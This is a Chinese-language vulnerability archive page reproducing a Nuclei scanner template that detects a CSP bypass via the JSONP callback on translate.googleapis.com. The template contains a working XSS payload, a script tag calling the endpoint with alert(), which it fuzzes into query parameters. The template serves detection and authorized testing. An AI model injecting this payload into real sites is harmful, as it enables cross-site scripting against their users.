---
title: 'googleapis-translate-csp-bypass: Content-Security-Policy Bypass - Google APIs Translate'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Google APIs Translate
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/googleapis-translate-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/7uTmZRjIv6-hMB6Kq_zsr08vklvkpRNbGNRiJR9z7tIHb0N-7PkJ2iBrsVGtm38a10oG0oIoMsvCzGOtkbB_SSu8q2SXKNjMas8a0S5FSiw7kfO8dkIz9DkBUQEunwvpc2Im
references:
- https://swisskyrepo.github.io/PayloadsAllTheThings/XSS%20Injection/4%20-%20CSP%20Bypass/
- https://www.freshleafdigital.co.uk/blog/how-to-get-google-translate-working-with-content-security-policy
- https://translate.googleapis.com/$discovery/rest?version=v3&callback=alert()
- https://stackoverflow.com/questions/41052219/content-security-policy-translate-googleapis-com
- https://blog.deepsec.net/bypassing-csp-via-ajax-googleapis-com-dawid-czagan/
- https://www.youtube.com/watch?v=tTK4SZXB734
- https://csp-evaluator.withgoogle.com/
- https://csplite.com/csp/test73/
- https://github.com/mozilla/addons/issues/2477
- https://stackoverflow.com/questions/55450828/csp-block-google-translate
---

# googleapis-translate-csp-bypass: Content-Security-Policy Bypass - Google APIs Translate

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7uTmZRjIv6-hMB6Kq_zsr08vklvkpRNbGNRiJR9z7tIHb0N-7PkJ2iBrsVGtm38a10oG0oIoMsvCzGOtkbB_SSu8q2SXKNjMas8a0S5FSiw7kfO8dkIz9DkBUQEunwvpc2Im) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Google APIs Translate
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: googleapis-translate-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google APIs Translate
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,googleapis-translate,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "googleapis.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: googleapis_translate_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://translate.googleapis.com/$discovery/rest?version=v3&callback=alert();"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "googleapis_translate_csp_xss == true"
# digest: 4a0a00473045022100b0a04b05ed83ba62653d6a2bddcf657174b298d396e25d358f35c62bb3178d6102203234a21986adcab58a9d0a6741e4c69ca36a6619a40dd1c8871b92d56608bcce:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_googleapis-translate-csp-bypass-content-security-policy-bypass-google-apis-translate.yaml`](../../pocs/2025/2025_googleapis-translate-csp-bypass-content-security-policy-bypass-google-apis-translate.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/googleapis-translate-csp-bypass.yaml
- https://swisskyrepo.github.io/PayloadsAllTheThings/XSS%20Injection/4%20-%20CSP%20Bypass/
- https://www.freshleafdigital.co.uk/blog/how-to-get-google-translate-working-with-content-security-policy
- https://translate.googleapis.com/$discovery/rest?version=v3&callback=alert()
- https://stackoverflow.com/questions/41052219/content-security-policy-translate-googleapis-com
- https://blog.deepsec.net/bypassing-csp-via-ajax-googleapis-com-dawid-czagan/
- https://www.youtube.com/watch?v=tTK4SZXB734
- https://csp-evaluator.withgoogle.com/
- https://csplite.com/csp/test73/
- https://github.com/mozilla/addons/issues/2477
- https://stackoverflow.com/questions/55450828/csp-block-google-translate
